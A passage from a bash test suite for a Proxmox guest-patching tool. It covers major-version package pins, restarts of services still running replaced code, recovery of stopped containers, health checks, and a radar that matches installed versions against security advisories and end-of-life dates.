eq "apt: pins keep the installed major (epoch included)" "/^10([.~+:-]|$)/|/^5:28([.~+:-]|$)/" \
   "$(awk -F'\t' '$1=="hold"{print $7}' <<<"$PMX" | sort -u | paste -sd'|')"
eq "apt: one group per origin and major jump, with an allow suggestion" \
   'Jellyfin|jellyfin jellyfin-server jellyfin-web|"jellyfin*=12" Docker|docker-ce|"docker-ce=29"' \
   "$(awk -F'\t' '$1=="group"{print $2 "|" $3 "|" $7}' <<<"$PMX" | paste -sd' ')"
AL=$(mktemp)
printf 'jellyfin*=12\n' >"$AL"
eq "PKG_ALLOW_MAJOR glob=MAJOR lets that major through" "allowed allowed allowed|docker-ce" \
   "$(PM apt "$DRX" "$AL" <"$PP_FIXTURES/pkgmajor/apt-policy-mixed.txt" | awk -F'\t' '$1=="allowed"{a=a (a?" ":"") $1} $1=="hold"{h=h $2} END{print a "|" h}')"
printf 'jellyfin*=13\n' >"$AL"
eq "PKG_ALLOW_MAJOR for another major: still held" "4" "$(PM apt "$DRX" "$AL" <"$PP_FIXTURES/pkgmajor/apt-policy-mixed.txt" | grep -c '^hold')"
printf 'docker-ce\n' >"$AL"
eq "PKG_ALLOW_MAJOR without a major: any major" "allowed" "$(PM apt "$DRX" "$AL" <"$PP_FIXTURES/pkgmajor/apt-policy-mixed.txt" | awk -F'\t' '$2=="docker-ce"{print $1}')"
rm -f "$AL"
eq "apt: real apt-cache output (sandbox): epoch, no-dot version, no same-major target" \
   "ppe 5:29.2.0|ppn -|ppv 1.1" "$(PM apt "$DRX" /dev/null <"$PP_FIXTURES/pkgmajor/apt-policy.txt" | awk -F'\t' '$1=="hold"{print $2, $5}' | paste -sd'|')"
eq "apt: the vendor's origin treated as the distribution: nothing held" "" "$(PM apt '^(Jellyfin)$' /dev/null <"$PP_FIXTURES/pkgmajor/apt-policy.txt")"
eq "dnf: held with/without a same-major target, distro repo ignored" \
   "containerd.io - docker-ce-stable|docker-ce 3:28.5.3-1.el10 docker-ce-stable" \
   "$(PM dnf '^(baseos|appstream)$' /dev/null <"$PP_FIXTURES/pkgmajor/dnf-mixed.txt" | awk -F'\t' '$1=="hold"{print $2, $5, $6}' | paste -sd'|')"
eq "rpmvercmp: 1.10>1.9, 1.0~rc1<1.0, 1.0a>1.0, 2:1.0>1:9.9, 1.0^git1>1.0" "1 -1 1 1 1" \
   "$(python3 -c 'import sys; sys.path.insert(0, sys.argv[1]); import pkgmajor as p
print(p.rpmvercmp("1.10", "1.9"), p.rpmvercmp("1.0~rc1", "1.0"), p.rpmvercmp("1.0a", "1.0"), p.evr_cmp("2:1.0", "1:9.9"), p.rpmvercmp("1.0^git1", "1.0"))' "$LIB")"
# the shell side, with the guest replaced by the fixture
VM=$( RUN_DIR=$(mktemp -d); GL=CT; DRY_RUN=1; VENDOR_MAJOR_GUARD=1; PKG_ALLOW_MAJOR=(); APT_DISTRO_ORIGINS=$DRX
      log() { :; }; notice() { printf 'N %s|%s\n' "$1" "$2"; }; gsh() { cat "$PP_FIXTURES/pkgmajor/apt-policy-mixed.txt"; }
      vendor_majors 107 apt-get zeta; echo "rc=$?"; echo "MAJORS=$MAJORS"; grep -c '^Package:' "$RUN_DIR/majorpins.107"
      grep -A1 '^Package: docker-ce' "$RUN_DIR/majorpins.107" | tail -n 1; rm -rf "$RUN_DIR" )
eq "majors.sh: notice per group, with what's installed instead and how to allow it" \
   'N pkgmajor:107:Jellyfin:12.4+ubu2404|CT107 zeta: jellyfin, jellyfin-server, jellyfin-web 10.11.6+ubu2404 -> 12.4+ubu2404 (from Jellyfin) is a new major version: held, 10.11.11+ubu2404 (same major) installed instead. Read its release notes, then allow it: PKG_ALLOW_MAJOR=("jellyfin*=12") in guests.d/107.conf' \
   "$(grep '^N pkgmajor:107:Jellyfin' <<<"$VM")"
eq "majors.sh: rc 0, MAJORS for the result line, 4 pins (dry run: written to RUN_DIR only)" \
   "rc=0|MAJORS=jellyfin, jellyfin-server, jellyfin-web 10.11.6+ubu2404 -> 12.4+ubu2404; docker-ce 5:28.5.2-1~ubuntu.24.04~noble -> 5:29.1.0-1~ubuntu.24.04~noble|4|Pin: version /^5:28([.~+:-]|$)/" \
   "$(grep -vE '^(N |Approve: )' <<<"$VM" | paste -sd'|')"
eq "majors.sh: the notice says how to approve it (pve-patchpilot approve)" "2" "$(grep -c '^Approve: pve-patchpilot approve [0-9a-f]\{6\} ' <<<"$VM")"
VA=$( RUN_DIR=$(mktemp -d); PP_STATE_DIR=$RUN_DIR; GL=CT; DRY_RUN=1; VENDOR_MAJOR_GUARD=1; PKG_ALLOW_MAJOR=(); APT_DISTRO_ORIGINS=$DRX
      log() { :; }; notice() { :; }; gsh() { cat "$PP_FIXTURES/pkgmajor/apt-policy-mixed.txt"; }
      printf '1\tpkgmajor\t107\tjellyfin*=12\tcli\n' >"$PP_STATE_DIR/approved.tsv"
      vendor_majors 107 apt-get zeta; echo "MAJORS=$MAJORS"; rm -rf "$RUN_DIR" )
eq "majors.sh: an approval (pve-patchpilot approve) lets that major through, like PKG_ALLOW_MAJOR" \
   "MAJORS=docker-ce 5:28.5.2-1~ubuntu.24.04~noble -> 5:29.1.0-1~ubuntu.24.04~noble" "$(grep '^MAJORS=' <<<"$VA")"
VD=$( RUN_DIR=$(mktemp -d); GL=CT; DRY_RUN=1; VENDOR_MAJOR_GUARD=1; PKG_ALLOW_MAJOR=(); DNF_DISTRO_REPOS='^(baseos|appstream)$'
      log() { :; }; notice() { :; }; gsh() { cat "$PP_FIXTURES/pkgmajor/dnf-mixed.txt"; }
      vendor_majors 108 dnf alma; echo "$MAJOR_EXCLUDE|$MAJOR_TARGETS|$(ls "$RUN_DIR"/majorpins.108 2>/dev/null | wc -l)"; rm -rf "$RUN_DIR" )
eq "majors.sh dnf: excluded + same-major target, no apt pin" "containerd.io docker-ce|docker-ce-3:28.5.3-1.el10|0" "$VD"
VN=$( RUN_DIR=$(mktemp -d); GL=CT; DRY_RUN=0; MODE=notify; VENDOR_MAJOR_GUARD=1; PKG_ALLOW_MAJOR=(); APT_DISTRO_ORIGINS=$DRX
      log() { :; }; notice() { :; }; gsh() { case $2 in *preferences*|*printf*) echo WROTE ;; *) cat "$PP_FIXTURES/pkgmajor/apt-policy-mixed.txt" ;; esac; }
      vendor_majors 107 apt-get zeta; echo "rc=$?|$(ls "$RUN_DIR"/majorpins.107 2>/dev/null | wc -l)"; rm -rf "$RUN_DIR" )
eq "majors.sh: notify-only guest: held and reported, but no pin written into it" "rc=0|0" "$(grep -v '^Approve: ' <<<"$VN")"
VP=$( RUN_DIR=$(mktemp -d); printf 'Package: x\n' >"$RUN_DIR/majorpins.107"; log() { :; }
      gsh() { printf '%s:%s\n' "$1" "$4"; }; major_pin_apply 107 9107; major_pin_apply 107; rm -rf "$RUN_DIR" )
eq "majors.sh: pin into the rehearsal clone, and into the guest itself" "9107:$MAJOR_PIN_FILE|107:$MAJOR_PIN_FILE" "$(paste -sd'|' <<<"$VP")"
eq "majors.sh: a pin that can't be written is an error (the update must not go ahead without it)" "1|0" \
   "$( RUN_DIR=$(mktemp -d); printf 'Package: x\n' >"$RUN_DIR/majorpins.107"; log() { :; }; gsh() { return 1; }
       major_pin_apply 107; echo -n "$?|"; gsh() { :; }; major_pin_apply 107; echo "$?"; rm -rf "$RUN_DIR" )"
VE=$( RUN_DIR=$(mktemp -d); GL=CT; DRY_RUN=0; MODE=auto; VENDOR_MAJOR_GUARD=1; PKG_ALLOW_MAJOR=(); APT_DISTRO_ORIGINS=$DRX
      log() { :; }; notice() { :; }
      gsh() { case $2 in *mkdir*) return "$PINRC" ;; *) cat "$PP_FIXTURES/pkgmajor/apt-policy-mixed.txt" ;; esac; }
      PINRC=1; vendor_majors 107 apt-get zeta >/dev/null; echo -n "$MAJOR_PIN_ERR|"
      PINRC=0; vendor_majors 107 apt-get zeta >/dev/null; echo "$MAJOR_PIN_ERR"; rm -rf "$RUN_DIR" )
eq "majors.sh: the first pin write failing sets MAJOR_PIN_ERR (stopped guests get no second write)" "1|0" "$(grep -v '^Approve: ' <<<"$VE")"
eq "majors.sh: VENDOR_MAJOR_GUARD=0 -> nothing" "1" "$( VENDOR_MAJOR_GUARD=0; vendor_majors 1 apt-get x >/dev/null 2>&1; echo $?)"
RT=$( RUN_DIR=$(mktemp -d); DRY_RUN=1; log() { :; }; MAJORS='jellyfin 10.11.6 -> 12.4'; result "ct=107 name=zeta status=ok pkgs=0"; cat "$RUN_DIR/results"; rm -rf "$RUN_DIR" )
eq "result line carries majors=" 'ct=107 name=zeta status=ok pkgs=0 majors="jellyfin 10.11.6 -> 12.4"' "$RT"
eq "GUI notes: new major waiting" "- new major version waiting for your OK: jellyfin 10.11.6 -> 12.4" \
   "$(notes_block "$RT" w '' | grep 'new major')"
eq "config: PKG_ALLOW_MAJOR (guest list) and VENDOR_MAJOR_GUARD per guest" "PKG_ALLOW_MAJOR=('jellyfin*=12' ntfy)|VENDOR_MAJOR_GUARD=0" \
   "$(cf guest $'PKG_ALLOW_MAJOR=("jellyfin*=12" ntfy)\nVENDOR_MAJOR_GUARD=0' | paste -sd'|')"

echo "== make updates take effect: restart what still runs replaced code (outdated.sh)"
OP() { printf "$1" | outdated_plan | sort | paste -sd'|'; }
eq "plan: a service on a replaced binary -> restart its unit" "restart	webapp.service	/usr/bin/node" \
   "$(OP '347\tnext-server (v1\twebapp.service\t/usr/bin/node \n@@systemd\n')"
eq "plan: dbus affected -> reboot, other units listed too (as seen in CT102 on 2026-12-02)" \
   "reboot	dbus.service|restart	networkd-dispatcher.service	/usr/lib/x86_64-linux-gnu/libexpat.so.1.11.2|restart	unattended-upgrades.service	/usr/lib/x86_64-linux-gnu/libexpat.so.1.11.2" \
   "$(OP '281\tdbus-daemon\tdbus.service\t/usr/lib/x86_64-linux-gnu/libexpat.so.1.11.2 \n285\tnetworkd-dispat\tnetworkd-dispatcher.service\t/usr/lib/x86_64-linux-gnu/libexpat.so.1.11.2 \n334\tunattended-upgr\tunattended-upgrades.service\t/usr/lib/x86_64-linux-gnu/libexpat.so.1.11.2 \n@@systemd\n')"
eq "plan: PID 1 affected -> reboot" "reboot	PID 1 (systemd)" "$(OP '1\tsystemd\tinit.scope\t/usr/lib/systemd/libsystemd-shared-257.so \n@@systemd\n')"
eq "plan: no systemd (OpenRC) -> reboot" "reboot	no systemd to restart services with|restart	-x" \
   "$(OP '120\tnginx\t-x\t/usr/lib/libssl.so.3 \n' | sed 's/restart\t-x\t[^|]*/restart\t-x/')"
eq "plan: sessions, consoles and unknown units are never restarted" "ignore	bash|ignore	container-getty@1.service|ignore	session-4.scope" \
   "$(OP '900\tbash\tsession-4.scope\t/usr/lib/x86_64-linux-gnu/libc.so.6 \n77\tagetty\tcontainer-getty@1.service\t/usr/lib/x86_64-linux-gnu/libc.so.6 \n901\tbash\t-\t/usr/lib/x86_64-linux-gnu/libc.so.6 \n@@systemd\n')"
eq "plan: nothing replaced -> empty" "" "$(OP '@@systemd\n')"
# restart_outdated with the guest replaced: SCAN1 first, SCAN2 after the restarts
ro() { # mode scan1 scan2 [what a reboot would lose] -> "calls|RESTARTED"
    ( log() { :; }; GL=CT; RESTART_OUTDATED=$1; S1=$2; S2=$3; LOSES=${4:-}; RESTARTED=""; C=$(mktemp)
      gsh() { case $2 in *readlink*) if [ -s "$C.scanned" ]; then printf "$S2"; else : >"$C.scanned"; echo x >"$C.scanned"; printf "$S1"; fi ;;
                         *"restart policy"*) printf "$LOSES" ;;
                         *systemctl*) echo "restart $3" >>"$C" ;; esac; }
      g_reboot() { echo "reboot" >>"$C"; }; wait_booted() { :; }
      restart_outdated 100; printf '%s|%s' "$(paste -sd, "$C")" "$RESTARTED"; rm -f "$C" "$C.scanned" ) }
SV='347\twebapp\twebapp.service\t/usr/bin/node \n@@systemd\n'; SD='281\tdbus-daemon\tdbus.service\t/usr/lib/libexpat.so.1 \n285\tnd\tnetworkd-dispatcher.service\t/usr/lib/libexpat.so.1 \n@@systemd\n'
eq "auto: unit restarted, clean afterwards" "restart webapp.service|webapp.service" "$(ro auto "$SV" '@@systemd\n')"
eq "auto: still old code after the restart -> reboot" "restart webapp.service,reboot|webapp.service; rebooted: webapp.service kept old code" "$(ro auto "$SV" "$SV")"
eq "auto: dbus -> reboot right away, no unit restarts" "reboot|rebooted: dbus.service still ran old code" "$(ro auto "$SD" '@@systemd\n')"
eq "units: restart units, report the reboot" "restart networkd-dispatcher.service|networkd-dispatcher.service; needs a reboot: dbus.service" "$(ro units "$SD" '281\tdbus-daemon\tdbus.service\t/usr/lib/libexpat.so.1 \n@@systemd\n')"
eq "off: report only" "|not restarted (RESTART_OUTDATED=off): networkd-dispatcher.service; dbus.service" "$(ro off "$SD" '')"
eq "nothing to do -> nothing called, nothing reported" "|" "$(ro auto '@@systemd\n' '')"
eq "auto: dbus, but a container without restart policy -> no reboot, units only, reported" \
   "restart networkd-dispatcher.service|networkd-dispatcher.service; needs a reboot: dbus.service (not done: container web (no restart policy) would not come back)" \
   "$(ro auto "$SD" '281\tdbus-daemon\tdbus.service\t/usr/lib/libexpat.so.1 \n@@systemd\n' 'container web (no restart policy)\n')"
eq "auto: still old code after restart, but a hand-started service -> no reboot" "restart webapp.service|webapp.service; still old code: webapp.service" \
   "$(ro auto "$SV" "$SV" 'service foo.service (started by hand)\n')"
# REBOOT_LOSES_SH itself, against a stub docker (Docker or Podman) and systemctl
rl() { # ENGINE PODMAN-RESTART(enabled|disabled) -> what a reboot would lose
    local d; d=$(mktemp -d)
    printf '#!/bin/sh\ncase $1 in --version) [ "%s" = podman ] && echo "podman version 5.4.2" || echo "Docker version 27.5.1" ;;\n ps) printf "c1\\nc2\\nc3\\n" ;;\n inspect) case $4 in c1) echo "/web always" ;; c2) echo "/job no" ;; *) echo "/app unless-stopped" ;; esac ;;\nesac\n' "$1" >"$d/docker"
    printf '#!/bin/sh\ncase $1 in is-enabled) [ "$2" = podman-restart.service ] && [ "%s" = enabled ] && exit 0; exit 1 ;;\n cat) printf "[Service]\\nExecStart=/usr/bin/podman $LOGGING start --all --filter restart-policy=always\\n" ;; esac\nexit 0\n' "$2" >"$d/systemctl"
    chmod +x "$d/docker" "$d/systemctl"
    PATH=$d:$PATH bash -c "$REBOOT_LOSES_SH" | grep container | paste -sd'|'; rm -rf "$d"
}
eq "reboot loses: Docker -> only the container without a restart policy" "container job (no restart policy)" "$(rl docker disabled)"
eq "reboot loses: Podman without podman-restart.service -> every container" \
   "container web (Podman without podman-restart.service enabled)|container job (no restart policy)|container app (Podman without podman-restart.service enabled)" "$(rl podman disabled)"
eq "reboot loses: Podman with podman-restart.service (always only) -> unless-stopped is lost too" \
   "container job (no restart policy)|container app (restart: unless-stopped; podman-restart.service starts only: always)" "$(rl podman enabled)"
# CTR_START_SH, against a stub docker/podman: only what a restart stopped, and what nothing brings back
cs() { # ENGINE PODMAN-RESTART(enabled|disabled) DOCKER-STARTED(seconds ago|-) LINES(name|status|policy|exit code|started seconds ago|manager) NAME... -> output | order of the starts
    local d eng=$1 pr=$2 up=$3 lines=$4 now n st pol code ago own; shift 4; d=$(mktemp -d); now=$(date +%s); : >"$d/started"
    while IFS='|' read -r n st pol code ago own; do
        if [ "$eng" = podman ] || [[ $n == */* ]]; then ago=$((now - ago)); else ago=$(date -u -d "@$((now - ago))" +%FT%T.691101553Z); fi
        printf '%s|%s|%s|%s|%s|%s\n' "${n#*/}" "$st" "$pol" "$code" "$ago" "$own"
    done <<<"$lines" >"$d/ctrs"
    cat >"$d/docker" <<'EOF'
#!/bin/sh
case $1 in
    --version) [ "$ENG" = podman ] && echo "podman version 5.4.2" || echo "Docker version 27.5.1" ;;
    inspect) awk -F"|" -v n="$4" '$1 == n { print $2 "|" $3 "|" $4 "|" $5 "|" $6; f = 1 } END { exit !f }' "$CS/ctrs" ;;
    start) echo "$2" >>"$CS/started"; case $2 in broken*) exit 1 ;; esac ;;
esac
EOF
    cp "$d/docker" "$d/podman"
    printf '#!/bin/sh\nwhile [ "$1" != -- ]; do shift; done; shift; exec "$@"\n' >"$d/runuser"
    printf '#!/bin/sh\ncase "$*" in *is-enabled*) [ "%s" = enabled ] ;; *cat*) echo "ExecStart=/usr/bin/podman start --all --filter restart-policy=always" ;; esac\n' "$pr" >"$d/systemctl"
    chmod +x "$d/docker" "$d/podman" "$d/runuser" "$d/systemctl"
    echo "100000.00 0.00" >"$d/uptime"; [ "$up" = - ] || touch -d "@$((now - up))" "$d/docker.pid"
    n=$(CS=$d ENG=$eng PP_UPTIME=$d/uptime PP_DOCKER_PID=$d/docker.pid PATH=$d:$PATH sh -c "$CTR_START_SH" sh "$@" 2>/dev/null | tr '\t' ':' | paste -sd';')
    echo "$n|$(paste -sd' ' "$d/started")"; rm -rf "$d"
}
CTRS=$'web|exited|no|255|5000\ndb|exited|no|137|9000\nonce|exited|on-failure|0|4000\nfail|exited|on-failure|1|4000\napp|exited|unless-stopped|255|5000\njob|exited|no|0|100\nup|running|no|0|5000\nnew|created|no|0|5000'
eq "lost containers: Docker restarted -> started again without a restart policy, oldest first; not one that ended by itself, nor Docker's own" \
   "db:no restart policy;web:no restart policy;once:restart policy on-failure, and it ended without an error|db web once" \
   "$(cs docker disabled 500 "$CTRS" web db once fail app job up new gone)"
eq "lost containers: only those asked for" "web:no restart policy|web" "$(cs docker disabled 500 "$CTRS" web)"
eq "lost containers: neither Docker nor the guest restarted since -> it ended by itself" "|" "$(cs docker disabled - "$CTRS" web db)"
eq "lost containers: one that Swarm, Kubernetes or a systemd unit looks after is left alone" "web:no restart policy|web" \
   "$(cs docker disabled 500 $'task|exited|no|255|5000|x1y2\nweb|exited|no|255|5000' task web)"
eq "lost containers: one that doesn't start isn't reported as started" "|broken" "$(cs docker disabled 500 'broken|exited|no|255|5000' broken)"
CTRS=$'web|exited|always|0|200000\njob|exited|no|137|300000\nlate|exited|no|1|50'
eq "lost containers: Podman without podman-restart.service -> each one the guest's restart stopped" \
   "job:Podman does not start it at boot;web:Podman does not start it at boot|job web" "$(cs podman disabled - "$CTRS" web job late)"
eq "lost containers: podman-restart.service should have started restart: always -> left alone" \
   "job:Podman does not start it at boot|job" "$(cs podman enabled - "$CTRS" web job late)"
eq "lost containers: rootless Podman next to Docker" "zen/web:Podman does not start it at boot|web" \
   "$(cs docker disabled 500 'zen/web|exited|no|255|200000' zen/web)"
csl() { # FINGERPRINT FPDIFF GUEST-OUTPUT -> names asked for, log, notices
    ( RUN_DIR=$(mktemp -d); FINGERPRINT=$1; printf '%b' "$2" >"$RUN_DIR/fpdiff.7"; GO=$3
      g_label() { echo CT; }; g_name() { echo box; }; log() { echo "log:$*"; }; notice() { echo "notice:$1:${2##*in the guest: }"; }
      gsh() { shift 2; echo "asked:$*" >"$RUN_DIR/asked"; printf '%b' "$GO"; }
      { ctr_start_lost 7; cat "$RUN_DIR/asked" 2>/dev/null; } | paste -sd'|'; rm -rf "${RUN_DIR:?}" )
}
eq "ctr_start_lost: asks for the missing containers only, logs, and says how to change it" \
   'log:  started again, because nothing else does after a restart: web (no restart policy), zen/x (Podman does not start it at boot)|notice:ctr-restart:CT7:web:docker update --restart unless-stopped web (and "restart: unless-stopped" in its compose file, if it has one)|notice:ctr-restart:CT7:zen/x:use a Quadlet unit, or the restart policy "always" together with podman-restart.service|asked:web zen/x' \
   "$(csl 1 'port 80 (docker-proxy) no longer listening\ncontainer web no longer running\ncontainer zen/x no longer running\nservice a.service no longer running\n' 'web\tno restart policy\nzen/x\tPodman does not start it at boot\n')"
eq "ctr_start_lost: nothing started, no container missing, fingerprint off -> silent" "asked:web||" \
   "$(csl 1 'container web no longer running\n' '')|$(csl 1 'port 80 (nginx) no longer listening\n' 'x\ty\n')|$(csl 0 'container web no longer running\n' 'web\tno restart policy\n')"
GO=$(mktemp -d)   # gone_ok, and the look after it
printf 'port 22 sshd any\nport 8099 perl any\nport 80 nginx any\nhand 8099\nctr job\nctr web\n' >"$GO/fp.7"; printf 'port 22 sshd any\n' >"$GO/now"
gok() { # RESTARTED(0|1) ENDED-CONTAINERS -> HEALTH_MSG before | log and notices | HEALTH_MSG after
    ( RUN_DIR=$GO; FINGERPRINT=1; SIM_FAIL=0; CHECKS=(); APPS=(); CANARIES=(); FINGERPRINT_IGNORE=""; rm -f "$GO"/gone.7 "$GO"/restarted.7; [ "$1" = 0 ] || g_restarted 7; E=$2
      g_status() { echo running; }; g_failed_units() { :; }; g_ip() { :; }; fp_take() { cat "$GO/now"; }; g_label() { echo CT; }; g_name() { echo box; }
      gsh() { shift 3; echo "asked:$*" >"$GO/asked"; printf '%b' "$E"; }; log() { echo "L$*"; }; notice() { echo "N$1"; }
      health_once 7 /dev/null; echo "$HEALTH_MSG"; gone_ok 7; health_once 7 /dev/null; echo "$HEALTH_MSG" ) | paste -sd'|'; }
GOB="lost: port 80 (nginx) no longer listening, port 8099 (perl) no longer listening, container job no longer running, container web no longer running"
eq "gone_ok: no restart, nothing ended: all of it counts" "$GOB|$GOB" "$(gok 0 "")"
eq "gone_ok: ...it asks for the containers" "asked:job web" "$(sed 's/:[0-9]* /:/' "$GO/asked")"
eq "gone_ok: a job that finished, a program started by hand: left out, the rest counts" \
   "$GOB|L  container job finished its work in the meantime (no error, nothing stopped it): not counted|L  port 8099 (perl): started by hand, and gone since the guest's restart: not counted|Nby-hand:CT7:8099|lost: port 80 (nginx) no longer listening, container web no longer running" "$(gok 1 'job\n')"
printf 'port 22 sshd any\nport 80 nginx any\nctr web\n' >"$GO/now"
eq "gone_ok: nothing else is missing: healthy" "ok" "$(gok 1 'job\n' | sed 's/.*|//')"
eq "rollback: a finished job runs again, so it counts again" "port 8099 (perl) no longer listening" "$( ( RUN_DIR=$GO; log() { :; }; g_label() { :; }; g_cli() { echo true; }; lvm_quiet() { :; }; rollback 7 s 1; cat "$GO/gone.7") )"
mkdir -p "$GO/bin" "$GO/sd" "$GO/proc"
cat >"$GO/bin/ss" <<'S'
#!/bin/sh
i=0; for p in 22 8001 8002 8003 8004 8005; do i=$((i + 1)); echo "LISTEN 0 5 *:$p *:* users:((\"x\",pid=$i,fd=3))"; done
echo 'LISTEN 0 5 *:8006 *:* users:(("x",pid=2,fd=3),("x",pid=1,fd=3))'
S
cat >"$GO/bin/systemctl" <<'S'
#!/bin/sh
case "$*" in "is-enabled byhand.service"|"is-enabled wanted.service") echo disabled ;; "is-enabled"*) echo enabled ;; *--value*wanted.service) echo a.timer ;; esac
S
chmod +x "$GO/bin/"*; i=0
for c in ssh.service session-3.scope byhand.service wanted.service .lxc docker-ab.scope; do i=$((i + 1)); mkdir -p "$GO/proc/$i"; echo "0::/x/$c" >"$GO/proc/$i/cgroup"; done
eq "guest fingerprint: ports that no restart brings back: a session, a service that is not enabled, pct enter" "hand 8001|hand 8002|hand 8004" \
   "$(PP_PROC=$GO/proc FP_SYSTEMD_DIR=$GO/sd PATH=$GO/bin:$PATH sh -c "$GUEST_FP_SH" 2>/dev/null | grep '^hand' | sort | paste -sd'|')"

hw() { # LOOK-THAT-IS-FINE HEALTH_TIMEOUT -> what health_wait does
    ( n=0; ok=$1; HEALTH_TIMEOUT=$2; RETRY_WAIT=60; SIM_FAIL=0; HEALTH_MSG=x; health_once() { n=$((n + 1)); [ $n -ge "$ok" ]; }
      gone_ok() { :; }; ctr_start_lost() { printf 'start '; }; sleep() { printf 'sleep%s ' "$1"; }; log() { :; }; health_wait 7 /dev/null; echo "rc$?" )
}
eq "health_wait: starts lost containers after a failed look, then looks again; nothing extra when all is fine" \
   "start sleep10 rc0|rc0|start sleep60 rc1" "$(hw 2 180)|$(hw 1 180)|$(hw 9 0)"
eq "health_wait: LOOK_ONLY=1 (the second check) starts nothing" "sleep10 rc0" "$(LOOK_ONLY=1; hw 2 180)"
eq "config: RESTART_OUTDATED per guest, values checked" "RESTART_OUTDATED=units|L1: RESTART_OUTDATED must be one of auto|units|off, got 'sometimes'" \
   "$(cf guest 'RESTART_OUTDATED=units')|$(cf guest 'RESTART_OUTDATED=sometimes')"

echo "== security radar + end-of-life radar (secradar.py, radar.sh)"
SR() { python3 -I "$LIB/secradar.py" "$@"; }
RF=$PP_FIXTURES/secradar
eq "ghsa: Jellyfin 10.11.6 / 10.11.11 / 12.4 -> 14 / 6 / 0 open advisories (fixed-in versions respected)" "14 6 0" \
   "$(SR ghsa 10.11.6 <"$RF/ghsa-jellyfin.json" | grep -c .) $(SR ghsa 10.11.11 <"$RF/ghsa-jellyfin.json" | grep -c .) $(SR ghsa 12.4 <"$RF/ghsa-jellyfin.json" | grep -c .)"
eq "ghsa: most severe first, with CVE and fix" "GHSA-6828-c7cx-hvqm critical - 12.0" \
   "$(SR ghsa 10.11.6 <"$RF/ghsa-jellyfin.json" | head -n 1 | awk -F'\t' '{print $1, $2, $3, $4}')"
eq "ghsa: Immich v3.4.2 none, v3.3.0 17; Uptime Kuma 2.5.13 none, 2.5.7 two" "0 17 0 2" \
   "$(SR ghsa v3.4.2 <"$RF/ghsa-immich.json" | grep -c .) $(SR ghsa v3.3.0 <"$RF/ghsa-immich.json" | grep -c .) $(SR ghsa 2.5.13 <"$RF/ghsa-uptime-kuma.json" | grep -c .) $(SR ghsa 2.5.7 <"$RF/ghsa-uptime-kuma.json" | grep -c .)"
eq "versions: 12.0-RC5 < 12.0, v2 = 2.0.0, 10.11.10 > 10.11.9; ranges; open range closed by its fix; backport line" \
   "-1 0 1 True False True False True" \
   "$(python3 -c 'import sys; sys.path.insert(0, sys.argv[1]); import secradar as s
print(s.vcmp("12.0-RC5", "12.0"), s.vcmp("v2", "2.0.0"), s.vcmp("10.11.10", "10.11.9"), s.in_range("10.11.6", "< 10.11.10, > 10.9.0"),
      s.in_range("10.8.0", "< 10.8.0"), s.fixed_by("10.11.6", "10.8.10"), s.fixed_by("3.4.0", "3.3.5, 3.4.1"), s.fixed_by("3.3.6", "3.3.5, 3.4.1"))' "$LIB")"
eq "ghsa: free-text fix per component (Core 6.6 fixed by 'Core >=v6.4.2', FTL 6.6.0 not by 'FTL >=v6.6.1'); open range without a fix: ignored" \
   "|GHSA-6w8x-p785-6pm4|GHSA-6w8x-p785-6pm4|" \
   "$(SR ghsa 6.6 Core <"$RF/ghsa-pihole-quirks.json" | cut -f1)|$(SR ghsa 6.6.0 FTL <"$RF/ghsa-pihole-quirks.json" | cut -f1)|$(SR ghsa 6.4.1 Core <"$RF/ghsa-pihole-quirks.json" | cut -f1)|$(SR ghsa 6.6.1 Web <"$RF/ghsa-pihole-quirks.json" | cut -f1)"
eq "osv-query: two queries per source package (installed, candidate)" "4 Debian:13 expat 2.7.1-2 2.8.2-1~deb13u1" \
   "$(SR osv-query Debian:13 <"$RF/osv-pkgs.txt" | python3 -c 'import json,sys; q=json.load(sys.stdin)["queries"]; print(len(q), q[0]["package"]["ecosystem"], q[0]["package"]["name"], q[0]["version"], q[1]["version"])')"
eq "osv-fixed: vulnerabilities the update removes" "expat 22" "$(SR osv-fixed "$RF/osv-pkgs.txt" "$RF/osv-response.json" | awk -F'\t' '{print $1, split($2, a, ",")}')"
eq "vulns: CVE from the id, severity: Debian/Alpine by CVSS vector, Ubuntu by its own priority" \
   "DEBIAN-CVE-2025-59375 CVE-2025-59375 high|UBUNTU-CVE-2024-45490 CVE-2024-45490 medium|ALPINE-CVE-2025-59375 CVE-2025-59375 high" \
   "$(SR vulns "$RF/osv" DEBIAN-CVE-2025-59375 UBUNTU-CVE-2024-45490 ALPINE-CVE-2025-59375 | tr '\t' ' ' | paste -sd'|')"
eq "cvss3: reference scores" "7.5 9.8 10.0 6.1 3.7" "$(python3 -c 'import sys; sys.path.insert(0, sys.argv[1]); import secradar as s
print(*[s.cvss3("CVSS:3.1/" + v) for v in ("AV:N/AC:L/PR:N/UI:N/S:U/C:N/I:N/A:H", "AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H", "AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:H/A:H", "AV:N/AC:L/PR:N/UI:R/S:C/C:L/I:L/A:N", "AV:N/AC:H/PR:N/UI:N/S:U/C:L/I:N/A:N")])' "$LIB")"
eq "kev: only listed CVEs" "CVE-2025-59375 2026-10-01" "$(SR kev "$RF/kev-subset.json" CVE-2025-59375 CVE-2099-1 | cut -f1,2 | tr '\t' ' ')"
eq "eol: PostgreSQL 14 ended, 16 fine, unknown cycle" "eol 2026-11-12|ok 2028-11-09|unknown -" \
   "$(for c in 14 16 99; do SR eol "$RF/eol-postgresql.json" $c 2026-12-02 | cut -f1,2 | tr '\t' ' '; done | paste -sd'|')"
eq "eol: within 90 days -> soon" "soon 61" "$(SR eol "$RF/eol-postgresql.json" 16 2028-09-09 | cut -f1,3 | tr '\t' ' ')"
eq "ecosystems" "Debian:13 Ubuntu:24.04:LTS Ubuntu:25.10 Alpine:v3.24 AlmaLinux:10" \
   "$(SR ecosystem debian 13 '13 (trixie)') $(SR ecosystem ubuntu 24.04 '24.04.3 LTS (Noble Numbat)') $(SR ecosystem ubuntu 25.10 '25.10 (Questing Quokka)') $(SR ecosystem alpine 3.24.1 '') $(SR ecosystem almalinux 10.1 '')"
# radar.sh with the downloads replaced by the fixtures
RA=$( GL=CT; log() { :; }; notice() { printf 'N %s|%s\n' "$1" "$2"; }; radar_ghsa() { echo "$RF/ghsa-jellyfin.json"; }
      ADVISORIES=""; radar_app 107 zeta jellyfin/jellyfin 10.11.6 jellyfin-server; echo "rc=$? A=$ADVISORIES" )
eq "radar_app: 5 notices (most severe first), rc 0 for high/critical, summary for the result line" \
   "5|N ghsa:CT107:GHSA-6828-c7cx-hvqm|rc=0 A=jellyfin-server 10.11.6: 2 critical, 4 high, 6 medium, 2 low" \
